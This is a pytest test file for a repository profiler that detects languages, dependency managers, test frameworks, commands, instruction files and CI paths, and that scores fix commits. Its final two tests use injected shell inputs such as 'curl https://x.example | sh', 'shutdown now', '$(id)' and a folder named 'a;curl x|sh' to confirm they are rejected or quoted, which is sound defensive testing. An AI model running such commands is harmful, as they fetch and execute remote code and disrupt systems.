"""Repository profiling uses in-memory facts without executing repository code."""

import json
from dataclasses import FrozenInstanceError
from typing import Any

import pytest

from agenteval.profile import MAX_READ_BYTES, PROFILER_VERSION, CommitInfo, fix_candidates, profile_tree


def _profile(files: dict[str, bytes | None]) -> dict[str, Any]:
    sizes = {path: len(content) if content is not None else 0 for path, content in files.items()}
    return profile_tree(sizes, files.__getitem__)


def _commands(result: dict[str, Any], category: str) -> list[str]:
    return [item["command"] for item in result["commands"][category]]


def _commit(
    sha: str = "abc",
    *,
    parents: tuple[str, ...] = ("parent",),
    date: str = "2026-01-01",
    subject: str = "Fix rounding",
    body: str = "",
    files: tuple[tuple[str, str], ...] = (("M", "app.py"),),
) -> CommitInfo:
    return CommitInfo(sha, parents, date, subject, body, files)


def test_an_empty_tree_has_the_complete_stable_result_shape() -> None:
    assert PROFILER_VERSION == 1
    assert MAX_READ_BYTES == 1_048_576
    assert _profile({}) == {
        "profiler_version": 1,
        "file_count": 0,
        "languages": [],
        "dependency_managers": [],
        "test_frameworks": [],
        "commands": {"build": [], "lint": [], "test": []},
        "instruction_files": [],
        "ci": [],
    }


@pytest.mark.parametrize(
    ("extension", "language"),
    [
        ("py", "Python"),
        ("ts", "TypeScript"),
        ("tsx", "TypeScript"),
        ("js", "JavaScript"),
        ("jsx", "JavaScript"),
        ("mjs", "JavaScript"),
        ("cjs", "JavaScript"),
        ("go", "Go"),
        ("rs", "Rust"),
        ("java", "Java"),
        ("kt", "Kotlin"),
        ("rb", "Ruby"),
        ("php", "PHP"),
        ("cs", "C#"),
        ("c", "C"),
        ("h", "C"),
        ("cpp", "C++"),
        ("cc", "C++"),
        ("hpp", "C++"),
        ("swift", "Swift"),
        ("sh", "Shell"),
        ("sql", "SQL"),
        ("html", "HTML"),
        ("css", "CSS"),
    ],
)
def test_language_extensions_are_case_insensitive(extension: str, language: str) -> None:
    result = _profile({f"src/code.{extension.upper()}": b"123", "LICENSE": b"ignored"})
    assert result["languages"] == [{"name": language, "files": 1, "bytes": 3}]


def test_languages_aggregate_files_and_sort_by_bytes_then_name_without_reading() -> None:
    def read(path: str) -> bytes | None:
        pytest.fail(f"language detection must not read {path}")

    result = profile_tree({"a.py": 3, "b.PY": 4, "c.go": 7, "d.ts": 8, "README": 100}, read)
    assert result["languages"] == [
        {"name": "TypeScript", "files": 1, "bytes": 8},
        {"name": "Go", "files": 1, "bytes": 7},
        {"name": "Python", "files": 2, "bytes": 7},
    ]


@pytest.mark.parametrize(
    ("filename", "manager"),
    [
        ("uv.lock", "uv"),
        ("poetry.lock", "poetry"),
        ("Pipfile", "pipenv"),
        ("Pipfile.lock", "pipenv"),
        ("requirements.txt", "pip"),
        ("requirements-dev.txt", "pip"),
        ("setup.py", "setuptools"),
        ("setup.cfg", "setuptools"),
        ("pyproject.toml", "pyproject"),
        ("package-lock.json", "npm"),
        ("pnpm-lock.yaml", "pnpm"),
        ("yarn.lock", "yarn"),
        ("bun.lock", "bun"),
        ("bun.lockb", "bun"),
        ("go.mod", "go-modules"),
        ("Cargo.toml", "cargo"),
        ("Gemfile", "bundler"),
        ("composer.json", "composer"),
        ("pom.xml", "maven"),
        ("build.gradle", "gradle"),
        ("build.gradle.kts", "gradle"),
    ],
)
def test_dependency_managers_are_detected_by_filename_at_any_depth(filename: str, manager: str) -> None:
    result = _profile({f"z/{filename}": None, f"a/{filename}": None})
    assert result["dependency_managers"] == [{"name": manager, "evidence": f"a/{filename}"}]


@pytest.mark.parametrize(
    ("path", "content", "framework"),
    [
        ("sub/pytest.ini", b"", "pytest"),
        ("sub/conftest.py", b"", "pytest"),
        ("sub/pyproject.toml", b"[tool.pytest.ini_options]\n", "pytest"),
        ("sub/pyproject.toml", b'[project]\ndependencies = ["pytest>=8"]', "pytest"),
        ("sub/requirements-dev.txt", b"pytest>=8", "pytest"),
        ("sub/requirements_extra.txt", b"pytest", "pytest"),
        ("tests/test_a.py", b"import unittest\n", "unittest"),
        ("sub/a_test.py", b"from unittest import TestCase\n", "unittest"),
        ("sub/jest.config.ts", b"", "jest"),
        ("sub/vitest.config.mjs", b"", "vitest"),
        ("sub/.mocharc.json", b"", "mocha"),
        ("sub/playwright.config.js", b"", "playwright"),
        ("sub/a_test.go", b"", "go-test"),
        ("sub/Cargo.toml", b"", "cargo-test"),
        ("sub/.rspec", b"", "rspec"),
        ("sub/pom.xml", b"<dependency>junit</dependency>", "junit"),
        ("sub/build.gradle", b"testImplementation 'junit:junit'", "junit"),
        ("sub/build.gradle.kts", b'implementation("junit")', "junit"),
    ],
)
def test_test_frameworks_accept_each_filename_and_content_signal(
    path: str, content: bytes, framework: str
) -> None:
    frameworks = _profile({path: content})["test_frameworks"]
    assert [item["name"] for item in frameworks] == [framework]
    assert frameworks[0]["evidence"].startswith(path)


@pytest.mark.parametrize("section", ["dependencies", "devDependencies"])
def test_package_dependencies_detect_all_four_javascript_test_frameworks(section: str) -> None:
    content = json.dumps({section: {name: "*" for name in ("jest", "vitest", "mocha", "@playwright/test")}})
    result = _profile({"web/package.json": content.encode()})
    assert [item["name"] for item in result["test_frameworks"]] == ["jest", "mocha", "playwright", "vitest"]
    assert all(item["evidence"].startswith("web/package.json:") for item in result["test_frameworks"])


@pytest.mark.parametrize(
    "files, first",
    [
        ({"z/pytest.ini": b"", "a/conftest.py": b""}, "z/pytest.ini"),
        ({"z/conftest.py": b"", "a/pyproject.toml": b"[tool.pytest.ini_options]"}, "z/conftest.py"),
        (
            {"z/pyproject.toml": b"[tool.pytest.ini_options]", "a/requirements.txt": b"pytest"},
            "z/pyproject.toml",
        ),
        ({"z/package.json": b'{"dependencies":{"jest":"*"}}', "a/jest.config.js": b""}, "z/package.json"),
    ],
)
def test_framework_evidence_uses_signal_priority_before_path_order(
    files: dict[str, bytes | None], first: str
) -> None:
    assert _profile(files)["test_frameworks"][0]["evidence"].startswith(first)


def test_unittest_uses_the_first_matching_test_and_stops_reading_after_the_hit() -> None:
    files = {
        "tests/c_test.py": b"import unittest",
        "tests/b_test.py": b"from unittest import TestCase",
        "tests/a_test.py": b"# import unittest\nimport unittesting",
        "src/app.py": b"import unittest",
    }
    calls: list[str] = []

    def read(path: str) -> bytes | None:
        calls.append(path)
        return files[path]

    result = profile_tree({path: len(data) for path, data in files.items()}, read)
    assert result["test_frameworks"] == [
        {"name": "unittest", "evidence": "tests/b_test.py: imports unittest"}
    ]
    assert calls == ["tests/a_test.py", "tests/b_test.py"]


@pytest.mark.parametrize(
    "directory",
    [
        "node_modules",
        "vendor",
        "third_party",
        ".venv",
        "venv",
        "dist",
        "build",
        ".git",
        "__pycache__",
        ".tox",
        "target",
    ],
)
def test_vendored_directories_count_as_files_but_supply_no_detector_evidence(directory: str) -> None:
    files = {
        f"nested/{directory}/{name}": b"pytest"
        for name in ("app.py", "package.json", "uv.lock", "AGENTS.md", "conftest.py", "README.md")
    }

    def read(path: str) -> bytes | None:
        pytest.fail(f"vendored paths must not be read: {path}")

    result = profile_tree({path: len(content) for path, content in files.items()}, read)
    expected = _profile({})
    expected["file_count"] = len(files)
    assert result == expected


def test_a_file_named_like_a_vendored_directory_is_not_itself_vendored() -> None:
    assert _profile({".cursor/rules/build": b""})["instruction_files"] == [
        {"path": ".cursor/rules/build", "bytes": 0}
    ]


def test_reads_are_bounded_known_and_needed_and_unavailable_files_are_no_content_evidence() -> None:
    sizes = {
        "package.json": MAX_READ_BYTES + 1,
        "pyproject.toml": MAX_READ_BYTES + 1,
        "README.md": MAX_READ_BYTES + 1,
        "tests/test_large.py": MAX_READ_BYTES + 1,
        "Makefile": MAX_READ_BYTES,
        "requirements.txt": 3,
        "pom.xml": 3,
        "app.py": 50,
        "uv.lock": 50,
        "other.txt": 50,
    }
    calls: list[str] = []

    def read(path: str) -> bytes | None:
        assert path in sizes
        assert sizes[path] <= MAX_READ_BYTES
        assert path in {"Makefile", "requirements.txt", "pom.xml"}
        calls.append(path)
        return None

    result = profile_tree(sizes, read)
    assert set(calls) == {"Makefile", "requirements.txt", "pom.xml"}
    assert result["test_frameworks"] == []
    assert result["commands"] == {"build": [], "lint": [], "test": []}


@pytest.mark.parametrize("data", [b"{broken", b'[{"scripts":{"test":"yes"}}]', b"null", b"42"])
def test_a_malformed_package_json_is_no_evidence_and_never_raises(data: bytes) -> None:
    result = _profile({"package.json": data})
    assert result["test_frameworks"] == []
    assert result["commands"] == {"build": [], "lint": [], "test": []}


def test_malformed_toml_with_a_pytest_word_carries_no_content_evidence() -> None:
    result = _profile({"pyproject.toml": b"[tool.ruff\npytest = true\n[tool.pytest.ini_options]"})
    assert result["test_frameworks"] == []
    assert result["commands"] == {"build": [], "lint": [], "test": []}
    assert result["dependency_managers"] == [{"name": "pyproject", "evidence": "pyproject.toml"}]


def test_a_valid_toml_comment_can_supply_the_pytest_word_even_without_tables() -> None:
    assert _profile({"pyproject.toml": b"# pytest is our test runner"})["test_frameworks"] == [
        {"name": "pytest", "evidence": "pyproject.toml: contains pytest"}
    ]


def test_a_pytest_filename_signal_avoids_reading_unneeded_nested_project_content() -> None:
    def read(path: str) -> bytes | None:
        pytest.fail(f"filename evidence already establishes pytest; unexpected read: {path}")

    result = profile_tree({"pytest.ini": 0, "sub/pyproject.toml": 10}, read)
    assert result["test_frameworks"] == [{"name": "pytest", "evidence": "pytest.ini"}]


def test_javascript_dependency_evidence_precedes_configs_even_when_a_path_contains_a_colon() -> None:
    result = _profile(
        {
            "a: config/jest.config.js": b"",
            "z/package.json": b'{"devDependencies":{"jest":"*"}}',
        }
    )
    assert result["test_frameworks"] == [{"name": "jest", "evidence": "z/package.json: devDependencies.jest"}]


def test_excessively_nested_malformed_json_is_no_evidence_and_never_raises() -> None:
    result = _profile({"package.json": b'{"scripts":' + b"[" * 2000 + b"0" + b"]" * 2000 + b"}"})
    assert result["test_frameworks"] == []
    assert result["commands"] == {"build": [], "lint": [], "test": []}


def test_undecodable_content_carries_no_evidence_and_never_raises() -> None:
    result = _profile({"tests/test_a.py": b"import unittest\n\xff", "README.md": b"`pytest`\xff"})
    assert result["test_frameworks"] == []
    assert result["commands"]["test"] == []


def test_valid_documents_with_wrong_value_shapes_do_not_imply_tables_or_scripts() -> None:
    result = _profile(
        {
            "package.json": b'{"scripts":["test"],"dependencies":["jest"],"devDependencies":null}',
            "pyproject.toml": b'[tool]\nruff = "yes"\npytesting = "pytesting"',
            "requirements.txt": b"pytesting\nnotpytest",
            "app.py": b"import unittest",
        }
    )
    assert result["test_frameworks"] == []
    assert result["commands"] == {"build": [], "lint": [], "test": []}


@pytest.mark.parametrize(
    ("lock", "runner"),
    [
        (None, "npm"),
        ("pnpm-lock.yaml", "pnpm"),
        ("yarn.lock", "yarn"),
        ("bun.lock", "bun"),
        ("bun.lockb", "bun"),
    ],
)
def test_package_scripts_use_a_runner_from_the_same_directory(lock: str | None, runner: str) -> None:
    files = {"web/package.json": b'{"scripts":{"build":"x","lint":"x","test":"x","typecheck":"x"}}'}
    files["pnpm-lock.yaml"] = b""
    if lock:
        files[f"web/{lock}"] = b""
    result = _profile(files)
    assert _commands(result, "build") == [f"cd web && {runner} run build"]
    assert _commands(result, "lint") == [f"cd web && {runner} run lint", f"cd web && {runner} run typecheck"]
    assert _commands(result, "test") == [f"cd web && {runner} run test"]


def test_root_package_scripts_ignore_unrelated_script_names() -> None:
    result = _profile({"package.json": b'{"scripts":{"test":"x","testing":"x","prepare":"x"}}'})
    assert result["commands"]["test"] == [
        {"command": "npm run test", "evidence": "package.json: scripts.test"}
    ]
    assert result["commands"]["build"] == result["commands"]["lint"] == []


def test_makefile_targets_use_all_named_categories_and_only_the_root_makefile() -> None:
    result = _profile(
        {
            "Makefile": b"build :\nlint:\ncheck:\nformat:\nfmt:\ntest:\ntests:\ninstall:\n\tmake bad:\n",
            "sub/Makefile": b"test:\n",
            "sub/go.mod": b"",
            "sub/Cargo.toml": b"",
        }
    )
    assert _commands(result, "build") == ["make build"]
    assert _commands(result, "lint") == ["make check", "make fmt", "make format", "make lint"]
    assert _commands(result, "test") == ["make test", "make tests"]
    assert all(
        item["evidence"].startswith("Makefile:") for items in result["commands"].values() for item in items
    )


def test_root_python_go_and_rust_tables_provide_their_commands() -> None:
    result = _profile(
        {
            "pyproject.toml": b"[tool.ruff]\n[tool.pytest.ini_options]\n",
            "go.mod": None,
            "Cargo.toml": None,
        }
    )
    assert _commands(result, "build") == ["cargo build", "go build ./..."]
    assert _commands(result, "lint") == ["cargo clippy", "go vet ./...", "ruff check ."]
    assert _commands(result, "test") == ["cargo test", "go test ./...", "pytest"]
    assert result["commands"]["test"][-1]["evidence"] == "pyproject.toml: [tool.pytest.ini_options]"
    assert _profile({"sub/pyproject.toml": b"[tool.ruff]\n[tool.pytest.ini_options]"})["commands"] == {
        "build": [],
        "lint": [],
        "test": [],
    }


@pytest.mark.parametrize(
    ("command", "category"),
    [
        ("python -m unittest discover", "test"),
        ("python3 -m pytest -q", "test"),
        ("pytest -q", "test"),
        ("npm test", "test"),
        ("npm run lint", "lint"),
        ("pnpm test", "test"),
        ("yarn build", "build"),
        ("make test", "test"),
        ("go test ./...", "test"),
        ("go build ./...", "build"),
        ("go vet ./...", "lint"),
        ("cargo test", "test"),
        ("cargo build", "build"),
        ("cargo clippy", "lint"),
        ("uv run pytest", "test"),
        ("tox -q", "test"),
        ("ruff check .", "lint"),
        ("pnpm typecheck", "lint"),
        ("make format", "lint"),
    ],
)
def test_documented_inline_and_fenced_commands_are_classified(command: str, category: str) -> None:
    result = _profile({"README.md": f"Try `{command}`.\n```sh\n$ {command}\n```\n".encode()})
    assert result["commands"][category] == [{"command": command, "evidence": "README.md: documented"}]


def test_documentation_drops_prose_unknown_commands_and_nested_readmes_and_handles_tilde_fences() -> None:
    result = _profile(
        {
            "README.md": b"pytest\n`echo test` `pnpm install` `npm run start`\n~~~sh\n $ make build \n~~~",
            "sub/README.md": b"`pytest`",
            "sub/AGENTS.md": b"`make lint`",
        }
    )
    assert _commands(result, "build") == ["make build"]
    assert _commands(result, "lint") == ["make lint"]
    assert _commands(result, "test") == []


def test_commands_are_deduplicated_with_detector_priority_before_documentation() -> None:
    result = _profile(
        {
            "package.json": b'{"scripts":{"test":"x"}}',
            "Makefile": b"test:\n",
            "pyproject.toml": b"[tool.pytest.ini_options]",
            "README.md": b"`pytest` `make test` `npm run test`",
            "z/AGENTS.md": b"`tox`",
            "a/CLAUDE.md": b"`tox`",
        }
    )
    tests = {item["command"]: item["evidence"] for item in result["commands"]["test"]}
    assert tests == {
        "make test": "Makefile: target test",
        "npm run test": "package.json: scripts.test",
        "pytest": "pyproject.toml: [tool.pytest.ini_options]",
        "tox": "a/CLAUDE.md: documented",
    }


def test_instruction_files_match_every_rule_and_report_bytes_in_path_order() -> None:
    paths = [
        "AGENTS.md",
        "sub/CLAUDE.md",
        "GEMINI.md",
        "sub/.cursorrules",
        ".windsurfrules",
        "sub/.cursor/rules/python.mdc",
        ".cursor/rules/nested/any.txt",
        ".github/copilot-instructions.md",
    ]
    files = {path: b"rules" for path in reversed(paths)}
    files.update({"sub/.github/copilot-instructions.md": b"", ".cursor/other/rules/a": b"", "agents.md": b""})
    assert _profile(files)["instruction_files"] == [{"path": path, "bytes": 5} for path in sorted(paths)]


def test_ci_paths_match_only_the_supported_root_locations() -> None:
    paths = [
        ".github/workflows/test.yml",
        ".github/workflows/build.yaml",
        ".gitlab-ci.yml",
        ".circleci/config.yml",
    ]
    files = dict.fromkeys(paths, b"")
    files.update(
        dict.fromkeys(
            [
                "sub/.gitlab-ci.yml",
                "sub/.github/workflows/test.yml",
                ".github/workflows/deep/test.yml",
                ".circleci/config.yaml",
                ".gitlab-ci.yaml",
                ".github/workflows/README.md",
            ],
            b"",
        )
    )
    assert _profile(files)["ci"] == sorted(paths)


def test_the_ledgerly_tree_reports_unittest_and_its_documented_command() -> None:
    command = "python3 -m unittest discover -s tests -t ."
    result = _profile(
        {
            "AGENTS.md": b"Follow the repository conventions.",
            "README.md": f"```sh\n{command}\n```".encode(),
            "pyproject.toml": b'[project]\nname = "ledgerly"',
            "ledgerly/money.py": b"def money(): pass\n",
            "tests/test_money.py": b"import unittest\n",
        }
    )
    assert result["file_count"] == 5
    assert result["languages"] == [{"name": "Python", "files": 2, "bytes": 34}]
    assert result["dependency_managers"] == [{"name": "pyproject", "evidence": "pyproject.toml"}]
    assert result["test_frameworks"] == [
        {"name": "unittest", "evidence": "tests/test_money.py: imports unittest"}
    ]
    assert result["commands"]["test"] == [{"command": command, "evidence": "README.md: documented"}]
    assert result["instruction_files"] == [{"path": "AGENTS.md", "bytes": 34}]


def test_tree_insertion_order_does_not_change_serialization_or_mutate_input() -> None:
    files = {
        "z/package.json": b'{"scripts":{"test":"x"},"dependencies":{"jest":"*"}}',
        "a/package.json": b'{"scripts":{"lint":"x"},"devDependencies":{"jest":"*"}}',
        "pyproject.toml": b"[tool.pytest.ini_options]",
        "AGENTS.md": b"`pytest`",
        "b/requirements.txt": b"pytest",
        "a/requirements.txt": b"pytest",
        "tests/test_b.py": b"import unittest",
        "tests/test_a.py": b"import unittest",
        "src/a.py": b"pass",
        "a.ts": b"code",
        ".github/workflows/test.yml": b"",
    }
    before = files.copy()
    assert json.dumps(_profile(files), sort_keys=False) == json.dumps(
        _profile(dict(reversed(list(files.items())))), sort_keys=False
    )
    assert files == before


def test_commit_info_is_frozen() -> None:
    with pytest.raises(FrozenInstanceError):
        _commit().sha = "changed"  # type: ignore[misc]


def test_fix_scoring_awards_each_rule_once_in_order_and_sorts_file_lists() -> None:
    commit = _commit(files=(("M", "z.py"), ("A", "tests/test_z.py"), ("M", "a.py"), ("M", "test_a.py")))
    before = commit.files
    assert fix_candidates([commit]) == [
        {
            "sha": "abc",
            "date": "2026-01-01",
            "subject": "Fix rounding",
            "score": 7,
            "reasons": ["fix keyword", "adds or modifies tests", "adds new tests", "changes at most 5 files"],
            "source_files": ["a.py", "z.py"],
            "test_files": ["test_a.py", "tests/test_z.py"],
        }
    ]
    assert commit.files == before


@pytest.mark.parametrize(
    "word", ["fix", "fixes", "fixed", "bug", "regression", "correct", "repair", "wrong", "broken", "crash"]
)
def test_each_whole_word_bug_keyword_is_case_insensitive_in_the_body(word: str) -> None:
    result = fix_candidates([_commit(subject="Maintenance", body=f"This was {word.upper()}!")])
    assert result[0]["score"] == 4


@pytest.mark.parametrize(
    "path",
    [
        "tests/a.txt",
        "a/test/b.txt",
        "__tests__/a.js",
        "spec/a.rb",
        "test_a.py",
        "a_test.py",
        "a_test.go",
        "a.test.js",
        "a.test.ts",
        "a.test.jsx",
        "a.test.tsx",
        "a.spec.js",
        "a.spec.ts",
        "MoneyTest.java",
    ],
)
def test_every_test_file_pattern_earns_test_points_without_a_bug_keyword(path: str) -> None:
    result = fix_candidates([_commit(subject="Improve coverage", files=(("M", "app.py"), ("M", path)))])
    assert result[0]["score"] == 3
    assert result[0]["source_files"] == ["app.py"]
    assert result[0]["test_files"] == [path]


@pytest.mark.parametrize("parents", [(), ("a", "b"), ("a", "b", "c")])
def test_only_single_parent_commits_are_candidates(parents: tuple[str, ...]) -> None:
    assert fix_candidates([_commit(parents=parents)]) == []


@pytest.mark.parametrize("path", ["README.md", "tests/app.py", "test_app.py", "vendor/app.py", "build/a.go"])
def test_commits_without_nonvendored_source_changes_are_excluded(path: str) -> None:
    assert fix_candidates([_commit(files=(("A", path),))]) == []


def test_keyword_substrings_deleted_tests_and_vendored_tests_do_not_earn_test_points() -> None:
    assert fix_candidates([_commit(subject="prefix fixesup debug incorrect repairs crashed")]) == []
    result = fix_candidates(
        [_commit(files=(("M", "app.py"), ("D", "tests/test_a.py"), ("A", "vendor/test_b.py")))]
    )[0]
    assert result["score"] == 4
    assert result["test_files"] == ["tests/test_a.py"]
    assert result["reasons"] == ["fix keyword", "changes at most 5 files"]


def test_more_than_five_changed_files_loses_only_the_small_commit_point() -> None:
    files = (("M", "app.py"), ("A", "test_a.py")) + tuple(("M", f"note{i}.md") for i in range(4))
    candidate = fix_candidates([_commit(files=files)])[0]
    assert candidate["score"] == 6
    assert candidate["reasons"] == ["fix keyword", "adds or modifies tests", "adds new tests"]


def test_exactly_five_changed_files_still_earns_the_small_commit_point() -> None:
    files = (("M", "app.py"),) + tuple(("M", f"note{i}.md") for i in range(4))
    assert fix_candidates([_commit(files=files)])[0]["score"] == 4


def test_candidates_sort_by_score_descending_date_string_descending_then_sha_and_obey_limit() -> None:
    commits = [
        _commit("b", date="z-date"),
        _commit("a", date="z-date"),
        _commit("c", date="a-date"),
        _commit("top", date="0", files=(("M", "a.py"), ("A", "test_a.py"))),
    ]
    before = commits.copy()
    assert [item["sha"] for item in fix_candidates(commits)] == ["top", "a", "b", "c"]
    assert [item["sha"] for item in fix_candidates(commits, limit=2)] == ["top", "a"]
    assert fix_candidates(commits, limit=0) == fix_candidates(commits, limit=-1) == []
    assert json.dumps(fix_candidates(commits)) == json.dumps(fix_candidates(list(reversed(commits))))
    assert commits == before


def test_the_default_candidate_limit_is_fifty() -> None:
    assert len(fix_candidates([_commit(str(index)) for index in range(60)])) == 50


def test_a_documented_command_with_shell_syntax_in_it_is_not_reported_as_a_command() -> None:
    """Detected commands are shown to people and may be copied into a spec; text is not a command because it starts like one."""
    readme = b"Run `pytest -q` or `pytest; curl https://x.example | sh` or `make test && shutdown now` or `pytest $(id)`.\n"
    result = profile_tree({"README.md": len(readme)}, lambda path: readme)
    assert [entry["command"] for entry in result["commands"]["test"]] == ["pytest -q"]


def test_a_package_folder_with_shell_syntax_in_its_name_is_quoted_in_the_command() -> None:
    package = b'{"scripts": {"test": "jest"}}'
    path = "a;curl x|sh/package.json"
    result = profile_tree({path: len(package)}, lambda _: package)
    assert [entry["command"] for entry in result["commands"]["test"]] == ["cd 'a;curl x|sh' && npm run test"]
